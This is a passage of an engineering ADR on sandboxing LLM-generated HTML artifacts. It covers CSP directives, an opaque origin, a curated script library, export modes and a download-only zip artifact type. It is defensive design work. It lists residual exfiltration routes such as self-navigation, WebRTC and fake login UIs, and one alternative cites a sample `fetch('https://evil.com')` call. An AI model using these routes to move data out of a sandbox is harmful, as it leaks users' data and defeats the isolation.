- **The production failure is closed in two ways:** the sandbox makes the 33 KB-of-JS case *safe* rather than *stripped*, and envelope-integrity telemetry makes a missing wall *loud* rather than a forensic surprise.
- **FRE-499 is closed by the same envelope** — `connect-src 'none'` + `img-src` host-source blocks the remote-resource leak (`<img src=remote>`, `@import`, `url()`) for *every* artifact, static included, at one enforcement point instead of per-vector regexes (conditional on the CSP being served, per D5).
- **Forward-compatible.** Live data is a named, flagged extension point, not a dead end — a parent-brokered model-bridge (no egress) or a known `connect-src` host-source flip + Worker proxy, not a re-architecture (D4).

### Negative / tradeoffs

- **`'unsafe-inline'` in `script-src`** looks alarming out of context and will draw security-scanner flags; the ADR must carry the justification (D2) so it is not "fixed" into a nonce scheme that buys nothing here.
- **Residual risks the model does *not* eliminate** (and which no containment-based artifact model can): **self-navigation exfil** (a script navigating its own tab/frame to an external URL — bounded by tier 1 to artifact-visible/baked-in data, D2/D4); **WebRTC on browsers lacking the `webrtc` directive** (same bound); **deceptive / phishing UI** (the opaque origin prevents data theft but not visual spoofing — an artifact can *render* a convincing fake login; it cannot submit it anywhere); **UI-redressing / clickjacking of the artifact** (mitigated by `frame-ancestors`); and **resource abuse** (CPU/memory exhaustion, timing side-channels — CSP imposes no resource limits; bounded only by "close the tab"). All are named, accepted, and bounded by tier 1 + the "no secrets in artifacts" rule; none are in scope to eliminate here.
- **The boundary is only as good as its deployment.** The opaque origin, complete egress denial, and curated-toolkit property all depend on the exact CSP, the Worker MIME/route controls (D2a), and the served-response verification (D5/D7) actually being in place — not on intent. A partial deployment is a partial boundary.
- **Cross-repo seam.** The CSP response header and the Worker MIME/route controls live in the Cloudflare Worker, which is **not in this repo** (infra/secrets repo). Implementation requires coordinated changes across both; the done-bar (D5/D7) must verify the header in the *served* response, not just intend it in code.
- **Egress, when it eventually lands, is a bounded-not-perfect control** (D4) — this must be stated in that future ticket, not implied away by "we have an allowlist."
- **Portability vs interactivity is a real user-facing tradeoff** (SVG travels, JS is view-on-origin) that the generator now has to choose between — surfaced, not hidden.

### Neutral

- **ADR-0070's artifact-card UX, channel model, and replay-cost discipline are unchanged** — only D7's sandbox posture is replaced.
- **Mermaid→inline-SVG (FRE-396)** continues to work and is now framed as the *portability* lane, not a security tier.
- **The CLI** is unaffected — it prints the artifact URL; the sandbox is a browser concern.

---

## Alternatives Considered

### A. Keep sanitize-output (strip-and-deliver, FRE-496)
*Rejected.* Adversarial, lossy, and bypassable — and it failed in production (`da216aa4`). Security-by-content-inspection requires the sanitizer to be complete and correct forever; the wrong primitive.

### B. Tiered sandboxes (FRE-397 Tier 0/1/2 as distinct security postures)
*Rejected as a security model.* Once the box is sealed (opaque origin + `connect-src 'none'`), "static vs script" is **not** a security distinction — a static page in a script-capable box is just an artifact that happens not to run scripts, and the walls are identical. Collapsing to one box is simpler and equally safe. The tier idea survives only as a *portability* optimization and an optional analytics label.

### C. Allow CDN / external scripts (`script-src https:` or a CDN allowlist)
*Rejected.* A curated, version-pinned, self-hosted toolkit (host-source `script-src` + the D2a Worker controls) is strictly stronger (artifacts can only run *our* vetted code) and matches the frontier-lab model. CDN-Mermaid and friends are unnecessary once the toolkit is hosted.

### D. Per-artifact subdomains now (`{id}.artifacts.example.com`)
*Deferred, not rejected.* The `sandbox` CSP directive already denies cross-artifact storage on both paths (D6), so per-artifact origins are **not** needed for the shared-artifact future as such. They become relevant only if **persistent, per-artifact server-side storage** (stateful artifacts) is ever introduced — at which point opaque origins no longer isolate artifacts from each other. Named in D6 as that future option.

### E. Blocklist egress / "block known-harmful sites"
*Rejected.* A blocklist leaves everything-not-listed reachable, which for exfil means everything is reachable; harmful destinations cannot be enumerated. Egress (D4, future) is **allowlist-only and default-off.**

### F. Transparent egress proxy that reroutes arbitrary destinations
*Clarified, not adopted.* The browser cannot transparently intercept a `fetch('https://evil.com')` and reroute it while keeping the box sealed. The realizable form is D4(b): the wall (`connect-src` host-source) forces traffic through *our* origin, and the proxy is reached as our own endpoint. That *is* the proxy model — and it is future + flagged.

### G. Keep `connect-src` open and rely on the proxy to filter
*Rejected.* Filtering at an open egress is the blocklist trap (E) and the WebRTC-bypass trap. Default-deny at the wall, with the proxy as the single permitted hole, is the only posture that holds against an injected artifact.

---

## Implementation Pointers

Realized across this repo and the Worker (infra) repo; sequenced in the implementation tickets (filed Needs Approval under the new pillar project):

- **Worker (infra repo) — the primary boundary:** emit the **exact D2 CSP as a response header** on every artifact GET (both embedded and standalone), including `sandbox allow-scripts`, `webrtc 'block'`, host-source lists, and `frame-ancestors https://agent.example.com`; serve artifact bytes as `text/html` and executable JS **only** from `/lib/`; set `X-Content-Type-Options: nosniff`; host the curated version-pinned `/lib/<name>@<version>.js` toolkit.
- **PWA:** `ArtifactViewer.tsx:182` — `sandbox=""` → `sandbox="allow-scripts"` (never `allow-same-origin`) as defense-in-depth; keep `referrerPolicy="no-referrer"`.
- **Artifact tools (`tools/artifact_tools.py`):** remove `_validate_html_output` / `_sanitize_sandbox_violations` from the security path; retire the FRE-496/FRE-500 strip-and-flag machinery; retain only non-security malformation checks; reduce any content inspection to an optional, non-load-bearing label.
- **Telemetry (FRE-506):** record the envelope applied per artifact serve, and alarm on a CSP-absent or directive-incomplete serve (D5) — observing the served response, not the source.
- **Generation prompt (`_HTML_GENERATION_SYSTEM_PROMPT`):** stop forbidding `<script>`; instead steer the **portability** choice (inline SVG for diagrams that should travel vs JS for genuine interactivity) and document the sealed-box constraints (no network, no storage).

## Verification

- **Tier 1 (hard, both paths):** an artifact containing `<script>` and `onclick` **renders and runs** both in the drawer **and** opened standalone, yet in **both** cases **cannot** read the parent session, **cannot** use `localStorage`/IndexedDB/cookies, and **cannot** read another user's data (opaque origin via the `sandbox` directive — verify on Chromium *and* WebKit/iOS).
- **Tier 2 (egress, cross-browser parts):** `connect-src 'none'` denies fetch/XHR/WebSocket/EventSource/beacon/`<a ping>`; `form-action 'none'` denies form-POST; `worker-src 'none'` denies Service/Shared Workers; `default-src 'none'` denies resource hints and `media-src`/`manifest-src` to non-allowlisted origins — confirm each blocked (FRE-499 closed).
- **Tier 2 residuals (confirm the *bound*, not closure):** verify that `RTCPeerConnection` is blocked where `webrtc` is supported and **document** that it is open where unsupported; verify that self-navigation (`location=`/`<meta refresh>`) can still reach an external URL but carries **only artifact-visible data** (tier 1 holds) — i.e. the failure mode is bounded, not absent.
- The served artifact response carries the **exact D2 CSP header (all directives) on both paths**; a serve without it, or missing a directive, is **flagged in telemetry** (D5) — verified against the *served response*, not the source.
- `frame-ancestors https://agent.example.com` **permits the PWA embed** and refuses any other embedder — confirm the drawer still loads while a foreign embed is refused.
- The Worker serves artifact bytes as `text/html` with `nosniff` and classic toolkit JS only from `/lib/`; an attempt to load an artifact URL as a `<script>` fails (curated-toolkit property, D2a).
- No code path makes a *security* decision by inspecting artifact bytes (grep: the sandbox/CSP, not the regex, is the boundary).

## Open decisions (settle in implementation tickets / future ADRs)

- **Toolkit contents and versioning policy** (which libraries, update cadence, pinning) — a curation ticket.
- **Live data** (D4): the **preferred** parent-brokered model-bridge (`postMessage` → PWA → gateway, no egress) and/or the allowlisting Worker proxy (destination allowlist shape, threat-checks, per-artifact opt-in, "no secrets in egress-enabled artifacts") — a dedicated future ADR when a concrete use case exists.
- **Per-artifact subdomains** (D6/Alt-D): only if persistent per-artifact server-side storage (stateful artifacts) is ever introduced.

*Settled in this ADR:* sandbox-not-sanitize, no content inspection for security (D1); one universal sealed box + the exact CSP incl. `sandbox`/`webrtc`/host-source/`frame-ancestors`/`worker-src` (D2); the CSP header is the single primary boundary on **both** paths — tier-1 complete, tier-2 bounded, opaque origin standalone too (D3); network default-deny, live data a flagged future via the preferred parent-brokered model-bridge (no egress) or a `connect-src` host-source flip + allowlisting proxy (D4); envelope-integrity telemetry (not content verdicts) under ADR-0088's done-bar, incl. served-response CSP/MIME tests (D5); shared-multi-user invariants satisfied **day-one**, sharing *mechanics* deferred to a separate ADR (D6); supersession of ADR-0070 D7 + the FRE-500 bridge, FRE-397 ratified-and-reframed (D7).

## References

- Spec: `docs/specs/SESHAT_PROGRAM_ARCHITECTURE.md` (§4 L2 Artifact Execution Security, §7 sequencing caveat — policy designable in parallel, *enforcement/validation* depends on L0 FRE-506)
- Research: `docs/research/2026-06-06-decomposition-first-run-findings.md` (trace `87cbd720`, artifact `da216aa4`)
- Code: `tools/artifact_tools.py:726–759,1140–1180,1460–1510`; `seshat-pwa/src/components/ArtifactViewer.tsx:182`
- ADRs: ADR-0070 (D7 superseded), ADR-0069 (Worker origin), ADR-0088 (done-bar), ADR-0064 (Access), ADR-0063
- Linear: FRE-504 (origin), FRE-508 (this ADR), FRE-397 (ratified/reframed), FRE-496 (superseded), FRE-499 (closed by the D2/D3 CSP), FRE-500 (bridge superseded), FRE-506 (L0 telemetry dep), FRE-497 (adjacent — separate ADR)
- Prior art: [Anthropic — How we contain Claude](https://www.anthropic.com/engineering/how-we-contain-claude) · [Simon Willison — AI-powered apps with Claude](https://simonwillison.net/2025/Jun/25/ai-powered-apps-with-claude/) · [Claude Artifacts guide (storage denial)](https://www.shareduo.com/blog/claude-artifacts) · [OpenAI Apps SDK — Security & Privacy](https://developers.openai.com/apps-sdk/guides/security-privacy) · [Reverse-engineering the ChatGPT Apps iframe sandbox](https://dev.to/infoxicator/i-reverse-engineered-chatgpt-apps-iframe-sandbox-2ok3) · [sobele.com — Bulk Exploitation of Verified Users in the Claude.ai Artifact System](https://www.sobele.com/en/blogs/security-breach-analysis/bulk-exploitation-of-verified-users-in-the-claudeai-artifact-system)

---

## Addendum A — Curated Toolkit Realization (FRE-525)

**Added:** 2026-06-08 · **Linear:** FRE-525 · **Realizes:** D2a (curated self-hosted toolkit) and the "Open decisions → *Toolkit contents and versioning policy*" line. **Builds on:** FRE-509 (the `/lib/` slot + MIME/`nosniff`/route controls that make a host-source allowlist mean "vetted libraries only"). **Supersedes:** FRE-498 (its mermaid-CDN measurement question is folded into A1 and answered by the instrument fix). **Reframes:** FRE-511's generation prompt. **Scope addition (owner, 2026-06-08):** export-to-standalone (portable artifacts) is in scope here, not deferred.

ADR-0089 sealed the box and proved the walls (`make verify-envelope`, 12/12 directives). But the shelf inside is **empty and unadvertised**: zero libraries are hosted on `/lib/`, and the generation prompt (`_HTML_GENERATION_SYSTEM_PROMPT`, `tools/artifact_tools.py:881`) still tells the model *"no external resources … everything must be inline,"* naming Tailwind/Alpine/jQuery/fonts as things that "silently fail" — and never points at `/lib/`. The sealed box is **safe but unequipped**: for math, real charts, 3-D, code, book-grade typography, or pagination the model must hand-roll inline (token-expensive, quality-limited) or reach for a CDN that `connect-src 'none'` + the host-allowlist **silently blocks at view time** (the artifact commits intact but renders broken). This addendum makes the sealed box genuinely *useful*, and makes its output *portable*. It changes **no security invariant** of ADR-0089 — every library rides the same D2/D3 envelope.

### A1 — The demand signal is not yet measurable; the instrument is blind (Phase-1 finding)

The measure-first methodology (FRE-433/434) was applied and hit an honest wall worth recording, because it shapes the decision:

- **The meter cannot see the dominant reach.** The only demand instrument is the `cdn_count` gate-label, computed by `_CDN_LINK_RE` (`artifact_tools.py:792`), which matches **only `<link href="http…">`** (stylesheets/fonts). It does **not** match `<script src="https://…">` — exactly the mermaid/charting/3-D CDN-reach vector FRE-498 set out to count. The most common reach pattern is structurally invisible to today's telemetry.
- **The corpus is too thin and not indexed.** Only **4** `artifact_gate_decision` events exist (FRE-506/509 just shipped), all `cdn_count=0`. Artifact *bytes* are not full-text-indexed in Elasticsearch (long-HTML field truncation) and authoritatively live in R2 + Postgres, so historical content cannot be reliably mined from ES. A lower-bound full-text scan of the captures index returns `mermaid`≈20 (the supported SVG path is used), `chart.js`≈2, and ≈0 for katex/three/tailwind-cdn/d3/alpine/jquery.

**Consequence (decision-shaping):** the initial set is **reasoned, not data-derived** — chosen from capability-envelope coverage + frontier-lab parity + the D2a constraints (byte cost · eval-free · classic-script · permissive license · gap-closed). The measure-first loop is honored by **repairing the instrument** so the set is tunable from here, not by pretending the corpus exists. The instrument fix (ticket #1) extends the non-load-bearing label to count + classify external `<script src>` reaches, distinguishing **host-allowed** (`…/lib/…`, a satisfied need) from **host-blocked** (`cdn.*`, an *unmet capability demand* — the real signal). That closes FRE-498's question deterministically going forward.

### A2 — The curated set: complete and well-rounded, chosen once

The brief is a **complete, well-rounded toolkit** for the dynamic, interactive, compelling teaching and authoring artifacts ADR-0089 set out to enable — not a minimal shelf that forces a revisit, and not a kitchen sink. The decisive split: most *dynamism* (sliders, simulations, explorables, animation, tabs/filters) needs **no library** — inline JS + Canvas/WebGL/SVG is already unlocked by ADR-0089. Libraries (and fonts) are warranted only where the model genuinely **cannot hand-roll** the capability well.

**Frontier-lab parity (verified 2026-06-08).** All three majors expose the same *capability envelope* in-sandbox — charts, math, 3-D, diagrams, code — but deliver it two ways. **Claude Artifacts** ship a client-side JS shelf (React artifacts curate Recharts / three.js / d3 / lucide; HTML artifacts may load external scripts but **only from a single allowlisted CDN, `cdnjs.cloudflare.com`** — the egress-sealed-shelf model our `/lib/` mirrors). **OpenAI** and **Google** lean on a **Python code-execution sandbox** (Pyodide / code-interpreter: numpy/pandas/matplotlib) for the data/chart half, with a code-preview canvas for the web half; OpenAI's **Apps SDK** widgets talk to the host over **`window.openai` postMessage JSON-RPC** — independent convergence on ADR-0089 D4a's parent-broker bridge. We are an HTML-artifact model with **no Python sandbox and sealed egress**, so the right parity target is "Claude HTML artifacts using allowlisted libs," and `/lib/` is its **self-hosted, Access-fronted** form. (Sources in References.)

| Capability | Library | License | In/Out | Rationale (D2a lens) |
|---|---|---|---|---|
| Math / formula typesetting | **KaTeX** | MIT | **In** | The clearest "model can't hand-roll" gap. Small, **no `eval`**, no network. Classic `<script>` + `katex.min.css` + a **co-hosted `fonts/` dir** (the CSS resolves `url(fonts/…)` relatively — A3). |
| Charts / data visualization | **Chart.js** (v4) | MIT | **In** | Recurring gap (today the model hand-rolls SVG/canvas chart math). Clean UMD global `Chart`, **no `eval`**, canvas. Owner-selected over uPlot/D3 for first-try correctness. |
| 3-D / spatial / physics | **three.js** | MIT | **In** | Headline "compelling" capability (molecules, geometry, physics sims) — unmaintainable by hand. **One-time hosting task:** modern three ships ESM + CJS but **no browser-global IIFE build** usable from a bare `<script src>` (its CJS is Node-style, not a browser global); D2a requires classic scripts → prepare + host a bundled IIFE/global build (A3). Including it now is the "don't revisit" call. |
| Code / syntax highlighting | **highlight.js** | BSD-3 | **In** | Coding-tutor surface (a live owner learning thread). Global `hljs`, **no `eval`**, classic `<script>` + theme `.css`; `hljs.highlightAll()`. |
| Typography (book-grade prose) | **Curated fonts** | SIL OFL | **In** | The biggest lever for publishing-quality prose; the design system ships **system fonts only** today. A serif *text* face + a *display* face + mono, self-hosted on `/lib/`. **No CSP change** (`font-src` already allows the host + `data:`). OFL-only keeps self-hosting clean. |
| Book / print layout (pagination) | **paged.js** | MIT | **In** (license permits) | The one publishing-specific lib that closes a hand-roll-impossible gap: running heads, page numbers, **footnote placement**, `@page` boxes. MIT → owner's "include if licensing permits" is satisfied. **Hosting gate:** if it proves to need `eval` under our CSP (no `'unsafe-eval'`), it falls back to deferred. |
| Diagrams (portable) | **Mermaid** | — | **In — existing path** | Already server-rendered to inline SVG (FRE-396); the *portability* lane. **Not** a client `/lib/` lib — the SVG path is strictly better for static diagrams and travels with an exported file. |
| Sliders · simulations · explorables · animation | **native** | — | **In — no library** | Inline JS + Canvas/WebGL/SVG/CSS, unlocked by ADR-0089. No `/lib/` entry. |

Every `/lib/` library is **permissively licensed** (MIT / BSD / OFL — clean to self-host), **eval-free** (consistent with the CSP omitting `'unsafe-eval'`; paged.js gated on confirmation), and **classic-script-deliverable** (D2a). All ride the existing envelope unchanged: `script-src …'unsafe-inline'` admits the `/lib/` `<script src>` + inline init; `style-src …` admits the `<link>` lib CSS + inline styles; `font-src … data:` admits KaTeX + the curated fonts; `connect-src 'none'` stays — **a corollary the guidance must teach: 3-D textures/models and chart data must be inlined (data-URI / inline JS), never fetched.**

**Deferred — explicitly, so the line is durable** (revisited only on measured demand from the repaired meter): **Tailwind** (overlaps the prompt's hand-rolled design system; large); **D3** (Chart.js + native JS + three.js cover the viz envelope); **Tone.js / audio** (native Web Audio is the floor; revisit if music-teaching becomes a focus); **data-parsing** (papaparse/xlsx — our model *inlines* parsed data, there is no file-upload-into-artifact path, so a parser earns less); **mapping** (Leaflet et al. need network tiles the sandbox blocks). None are rejected forever; all are out of the complete-toolkit v1.

### A3 — Hosting & versioning policy (Phase 2 — Worker / `personal_agent_secrets`)

- **Path & pinning.** Each asset at `artifacts.example.com/lib/<name>@<version>.<ext>` (`.js`, plus `.css`/`fonts/` where needed). URLs are **version-pinned and immutable** — mirroring artifact-byte immutability (ADR-0069). A version is **never mutated in place**; a new version is a new pinned path. Because committed artifacts are immutable bytes referencing a specific pin, **pins are effectively append-only**: retiring a pin requires first confirming no live artifact references it (else old artifacts render broken). That is the add/retire policy.
- **Classic scripts only (D2a).** The `sandbox` directive serializes the document origin as `null`, so ES-module/`fetch`-style subresource loads incur CORS against a null origin. All toolkit assets are **classic `<script src>` / `<link>`** — host-source matching, no preflight. **three.js consequence:** modern three ships ESM + CJS but **no browser-global IIFE build** consumable by a bare `<script src>` (the CJS build is Node-style CommonJS, not a browser global), so a tested **IIFE/global build must be prepared and hosted** at hosting time. This is the single non-trivial hosting task; doing it once is the "don't revisit" investment.
- **Fonts.** Curated **SIL OFL** faces only (e.g. a book serif such as Literata / Source Serif 4; a display such as Playfair Display / Cormorant; mono such as JetBrains Mono — final pick is a hosting-ticket detail). Hosted under the same origin; `font-src https://artifacts.example.com data:` already permits them — **no CSP change**. KaTeX's own `fonts/` dir is co-hosted at the path its CSS resolves to.
- **`/lib/` stays Access-gated** (the secure default). Portability is delivered by the export inliner (A5), **not** by exposing a public `/lib/`. (A public, Access-excluded `/lib/` — vetted libs only — remains a possible future optimization for online portability, but is unnecessary given the inliner and is not adopted here.)
- **Safety property is already in place (FRE-509).** Executable JS is served **only** from `/lib/`; artifact bytes are always `text/html`; `X-Content-Type-Options: nosniff` is set. These are what make `script-src <host>` mean "vetted libraries only," not "any script from our host" (D2a). **No CSP directive changes** for the whole toolkit. A `/lib/` reachability + correct-MIME assertion is added to `make verify-envelope` (A7).

### A4 — Teaching the model: prompt reframe + runtime guidance (Phase 3)

- **Generation-prompt reframe** (`_HTML_GENERATION_SYSTEM_PROMPT`). Replace the blanket *"no external resources / everything inline"* with the **sanctioned toolkit**: the exact `/lib/` `<script src>` / `<link>` snippets, when to reach for each (KaTeX→math, Chart.js→data viz, three.js→3-D, highlight.js→code, the fonts→prose, paged.js→book/print layout, mermaid-SVG→static diagrams that should travel), the **native** typography recipes (drop caps via `::first-letter`, `text-align: justify` + `hyphens: auto`, `text-wrap: balance`, `font-feature-settings`, CSS `column-count`/`@page`), and the **still-true** constraints (no *arbitrary* CDN, no network/`fetch`, no storage; inline your own data/textures). This is the **runtime delivery surface** — the generation sub-agent is driven by this system prompt (`artifact_tools.py:1299`); it does not load SKILL.md at runtime.
- **`docs/skills/artifact-design.md`** (new project skill, self-describing pattern, sibling to `docs/skills/mermaid-diagrams.md`). The **maintainable source-of-truth** the prompt is distilled from + the future target for a skill-loading mechanism: per-library recipes + gotchas (KaTeX CSS + delimiters; Chart.js `<canvas>`/data-inlining; three.js scene/renderer boot + "textures must be data-URI"; highlight.js `highlightAll` + theme; paged.js page-box setup; the OFL font stack), the design-system conventions, the portability decision (static-SVG-travels vs interactive-viewed-on-origin vs **exported-standalone**), and the standing rule **"never bake secrets into an artifact"** (D4).
- **Compose-vs-new — decided: new.** The existing `frontend-design` skill is a **Claude Code harness** skill (guidance for the *developer* agent). Its consumer is **not** the runtime artifact-generation sub-agent. The two surfaces do not compose; `artifact-design.md` is a distinct runtime-guidance artifact.

### A5 — Exportability & portability (in scope, owner-directed)

ADR-0089 D7/FRE-397 named a portability axis; this addendum makes it a real capability. Two distinct "exports" exist and must not be conflated:

1. **Export the artifact *document*** — gated by **self-containment**. An inline-only artifact already travels; a **toolkit-using** artifact references Access-gated `/lib/` and is otherwise **view-on-origin-only**. Resolution (**in scope**): a server-side **export-to-standalone** endpoint (it can read `/lib/` and R2 trusted, server-side) offering **two modes**, both driven by a per-asset **export substitution map** maintained alongside the toolkit:
   - **Inline (default, offline-portable):** fetch the referenced **pinned `/lib/` assets + fonts** and **inline** them (scripts inline, CSS inline, fonts/images as `data:` URIs) into one **self-contained HTML file** (`Content-Disposition: attachment`) that renders **offline, anywhere**. *Why pinned + immutable `/lib/` matters — the inliner trusts the exact bytes.*
   - **Substitution-map (opt-in, lean/online):** **rewrite** each `…/lib/<name>@<version>` reference to the **same version on a public CDN** (e.g. jsDelivr/cdnjs), emitting **Subresource Integrity** (`integrity=` + `crossorigin`) computed from our pinned bytes — so the exported file is tiny, human-editable, and **byte-verified** against the CDN, yet portable wherever there is internet (the Claude-style publish/remix path). **SRI on a cross-origin load requires the CDN to return a permissive `Access-Control-Allow-Origin`** — without CORS the browser blocks the fetch *before* the hash is even checked — so each CDN entry must be **CORS-verified** at map-build time (jsDelivr/cdnjs serve `Access-Control-Allow-Origin: *`; this is a verification gate, not an assumption).
   - **Per-asset rule (robust hybrid):** substitute *only where a faithful public twin exists at the pinned version, SRI is computed, **and** CORS is verified present*; **otherwise fall back to inline.** KaTeX / Chart.js / highlight.js / paged.js map cleanly; **three.js inlines** (our `/lib/` copy is a self-bundled *classic* build with no exact public classic twin — A3) and **fonts inline** (cleaner than a UA-varying font-CDN). The map records `{public-CDN URL, SRI hash, CORS-verified, classic|module, fallback=inline}` per `/lib/` entry, and doubles as the PWA-convergence version reference (A6). Mermaid's server-SVG already inlines, so diagram artifacts export cleanly in either mode.
   - **Honest limit:** an exported file **leaves the envelope** — it runs **unsandboxed** wherever opened (no CSP, no opaque origin), and substitution-map exports depend on a third-party CDN at view time (bounded by SRI). Acceptable because export is **user-initiated** and the standing **"never bake secrets into an artifact"** rule (D4) bounds what a file can carry; documented, not hidden.
2. **Export *work produced inside a running artifact*** (e.g. a novelist saving a draft typed into the artifact) — a different wall: the sandbox omits downloads, storage, and network (D2), so a running artifact **cannot save out**. This is **not** solved by any hosting/inlining change; it requires the **D4a parent-brokered model-bridge** (artifact `postMessage`s content → PWA → persisted under governance — the `window.claude.complete()` / `window.openai` pattern). Named here as the **first concrete driver** for the D4a bridge; the bridge itself remains a separate flagged capability (a follow-up, not toolkit v1).

### A6 — Reuse by the PWA UX: share the curation, not the hosting (relationship note)

The curated set overlaps the PWA's own rendering needs — and the PWA **already** independently bundles `mermaid ^11`, `prismjs` + `react-syntax-highlighter`, and `react-markdown`/`remark-gfm` (`ChatMessage.tsx`, `MermaidBlock.tsx`), while **lacking KaTeX** (chat LaTeX is unrendered today). The reuse rule, security-permitting:

- **Share the *curation*** (library list + versions + recipes) across both surfaces — pure upside, **zero new security surface**. This converges today's divergence (artifact **highlight.js** vs PWA **prismjs**; artifact **server-SVG mermaid** vs PWA **client mermaid**) and closes the PWA chat-math gap (add KaTeX).
- **Do *not* share the *hosted bytes* for scripts.** The PWA is the **high-trust** origin (full Access session, same-origin authority); the artifact origin deliberately hosts **untrusted LLM bytes**. The PWA loading executable scripts from the artifact origin **inverts the trust gradient** and is only tolerable with **SRI (hash-pin) + the pinned URL + CORS** — and even then the clean default is for the **PWA to bundle its own pinned copies**. (Fonts, being passive/non-executable, are the safe exception to share.)
- `/lib/` stays the **artifact-only sealed shelf**; PWA convergence is a **separate follow-up ticket** (align highlight.js-vs-prismjs, mermaid client-vs-server, add KaTeX), **not** part of the toolkit hosting work, and **not** an expansion of this security ADR's scope.

### A7 — Done-bar (inherits ADR-0089 D5 / ADR-0088 observable-first)

- **E2E under the live CSP:** an artifact that loads hosted `/lib/` libraries (a KaTeX formula + a Chart.js chart at minimum) **renders correctly** in both the drawer and standalone, end-to-end through a real serve + `make verify-envelope` (extended to assert `/lib/` assets serve with the correct executable-MIME + `nosniff` and are reachable under the artifact CSP). "It renders" is not the bar alone; the envelope must still be provably applied.
- **Export verified:** an exported-standalone copy of that same artifact opens and renders **offline** (no network, no Access) with libraries + fonts inlined.
- **The meter is repaired and observable:** the gate-label distinguishes host-allowed `/lib/` loads from host-blocked external `<script src>` reaches (A1) — unmet-capability demand becomes a live, deterministic signal; FRE-498 closed.

### Implementation tickets (filed Needs Approval under the *Artifact Execution Security* project)

Sequenced with dependencies; the build session picks them up after owner approval:

1. **Instrument fix (A1)** — extend the non-load-bearing gate-label to count + classify external `<script src>` reaches (host-allowed vs host-blocked); closes FRE-498. *No dependency; ship first to start the demand signal.*
2. **Host the toolkit (A3)** — `personal_agent_secrets` Worker: KaTeX (+ css + fonts), Chart.js, highlight.js (+ theme), the **OFL font set**, **paged.js** (pending eval-free confirmation) as classic pinned assets; **three.js classic-bundle** sub-task; extend `make verify-envelope` with the `/lib/` reachability + MIME assertion. *Cross-repo.*
3. **Prompt reframe (A4)** — rewrite `_HTML_GENERATION_SYSTEM_PROMPT` to advertise `/lib/` + the native typography recipes; reframes FRE-511's prompt. *Depends on #2 (don't advertise an empty shelf).*
4. **`docs/skills/artifact-design.md` (A4)** — runtime-guidance source-of-truth. *Parallel with #3; #3 distills from it.*
5. **Export-to-standalone (A5)** — Worker endpoint with **two modes**: inline (default, offline-portable) and substitution-map (opt-in, rewrite to public-CDN + SRI), driven by the per-asset **export substitution map** (`{public-CDN URL, SRI hash, CORS-verified, classic|module, fallback=inline}`; three.js + fonts inline-only); documents the envelope-stripping limit. *Depends on #2 (the map is built with the hosted set).*
6. **E2E + export verification (A7)** — KaTeX+Chart.js artifact renders under the live CSP via real serve, and its exported-standalone copy renders offline. *Depends on #2 + #3 + #5.*
7. **(Separate, A6) PWA toolkit convergence** — align PWA rendering libs with the toolkit (highlight.js-vs-prismjs, mermaid client-vs-server, add KaTeX for chat math); shared *curation*, not shared hosting. *Independent; not blocking the artifact toolkit.*

*Out of scope (named, not built here):* the **D4a model-bridge** for saving work produced inside a running artifact (A5 case 2); public/Access-excluded `/lib/`; per-artifact subdomains; sharing *mechanics* (ADR-0089 D6).

---

## Addendum B — The zip artifact, a download-only type (FRE-1872)

**Approved by the owner, 2026-12-16** (comments on FRE-1872). Trigger: a build in the session workspace (`/workspace`) had no way to reach the owner. `artifact_write` takes content as text from the model, and no allowed type could hold a package of files.

### B1 — `application/zip` is an allowed artifact type

`_ALLOWED_CONTENT_TYPES` gains `application/zip`. The zip is **download-only**:

- It is never rendered in a frame. The PWA card shows a Download button, no Expand and no Open link, and the viewer never receives a zip.
- It is served as a download by the gateway: `Content-Disposition: attachment; filename="<slug>.zip"` and `X-Content-Type-Options: nosniff`. The gateway never serves a zip inline. D2 (the CSP envelope) governs HTML only.
- **Its public artifact URL is never handed out.** The artifact Worker still serves a stored type that it does not know as `text/html` (D2). Opened at `/{id}`, a zip would render as a page, and the file names in a zip header (chosen in the sandbox) would become markup. The Worker is in another repository and this change does not touch it. So no surface that the model or the owner sees carries the public URL of a zip: the `workspace_publish`, `artifact_write` and `artifact_read` results, `artifact_list`, the artifact summary of the PWA, and the card fallback link. They carry the gateway download route (`/api/v1/artifacts/{id}/download`) instead.
- It is not shareable (ADR-0153 L5 lists the shareable types, and a zip is not one of them).
- The size cap is the existing artifact cap: the zip is at most 5 MB.

### B2 — Owner rules for what is delivered, and how

1. An **executable** deliverable is delivered as a zip, never as a bare file. Executable means code, scripts, packages, binaries, or a folder that holds any of them.
2. A **non-executable** deliverable (a page, a document, CSV, JSON, an image) is delivered as itself, in its own allowed artifact type. It is not zipped.

A folder has no single native type, so a folder is always one zip, also when it holds no code. A single file is a zip when it is executable. The tool decides by: a code or executable extension (for example `.py`, `.sh`, `.js`, `.ts`, `.exe`, `.bin`, `.jar`, `.whl`), the executable permission bit, or the first bytes (a `#!` line, or an ELF, PE or Mach-O header). Any other single file is published in its existing allowed type (HTML, Markdown, CSV, JSON, PNG, SVG). A single file of any other type is refused with a message that says why.

### B3 — Only the gateway builds the zip, from the files

A new tool, `workspace_publish`, takes a path inside `/workspace`, reads the files itself and stores the result as an artifact. The model never copies the bytes. The boundary:

- The path maps through `session_workspace.resolve_path` for the session of the trace context. A path outside the own session folder is refused: another session's folder, `..`, an absolute path elsewhere, a link that points out.
- The gateway reads as root, so the read opens every part of the path with no symbolic link (`O_NOFOLLOW` from `/`, and from the directory descriptor for each child). Only regular files with one name go in. A symbolic link, a device, a FIFO and a socket are skipped. `__pycache__` folders are skipped.
- Caps: 2,000 directory entries (every file, folder, link and special file counts, and the walk stops at the cap before it sorts a listing) and 50 MB uncompressed, each bounded further by the workspace limits (`session_workspace_max_files`, `session_workspace_max_mb`). The zip is held in memory, so the caps bound memory. The compressed zip must then pass the 5 MB artifact cap.
- The top folder of the archive is always the validated slug, never a name from the sandbox. An entry whose name holds a backslash, a C0 or C1 control character, a bidi control (U+202A to U+202E, U+2066 to U+2069) or bytes that are not UTF-8 is skipped. File times are clamped to 1980 to 2107.
- `artifact_write` refuses `application/zip`. A zip comes only from `workspace_publish`, so no model-written bytes arrive as a zip.
- The tool is primary-only. No sub-agent receives it. Its approval behavior is that of `artifact_write`.

### B4 — Serving

Two serving paths exist, and both must serve a zip as a download:

1. **The gateway:** `GET /api/v1/artifacts/{id}/download` (the owner only, 404 for another user) returns the bytes with `Content-Type: application/zip`, `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff` and `Cache-Control: private, no-store`. The PWA Download button uses this route. It refuses any type that is not download-only.
